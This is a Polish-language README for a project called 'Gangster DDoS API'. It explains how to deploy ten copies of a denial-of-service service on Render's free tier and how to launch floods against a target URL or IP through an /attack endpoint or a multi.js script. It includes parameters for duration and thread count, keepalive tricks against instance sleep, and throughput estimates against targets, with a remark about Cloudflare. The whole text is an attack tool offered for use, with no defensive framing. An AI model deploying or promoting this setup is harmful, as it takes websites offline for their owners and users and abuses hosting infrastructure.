# 💀 Gangster DDoS API

## Deploy na Render (10 instancji naraz)
1. Wrzuć folder na GitHub
2. render.com → New → **Blueprint**
3. Wskaż repo → Render sam postawi ddos-1 ... ddos-10
4. Skopiuj URL-e i wklej do `multi.js` w `ENDPOINTS`

## Użycie
- Pojedynczo: `https://ddos-1.onrender.com/attack?url=https://cel.com&time=30&threads=2000`
- Wszystkie 10 naraz (lokalnie): `node multi.js https://cel.com 60 2000`
- Budzenie: `node keepalive.js` albo UptimeRobot na `/health`

## Parametry
| param | default | opis |
|-------|---------|------|
| url   | – | cel (http/https) |
| ip    | – | cel jako ip:port |
| time  | 30 | sekundy (max 120) |
| threads | 1000 | równoległe req (max 5000) |
| method | GET | GET/POST |

## Limity
- Render free: ~100 Mbps egress, 750h/miesiąc, usypia po 15 min
- 10 instancji × ~1500 req/s realnie ≈ **~10-15k req/s** łącznie
- Cloudflare chroni – jak cel za CF to może przetrwać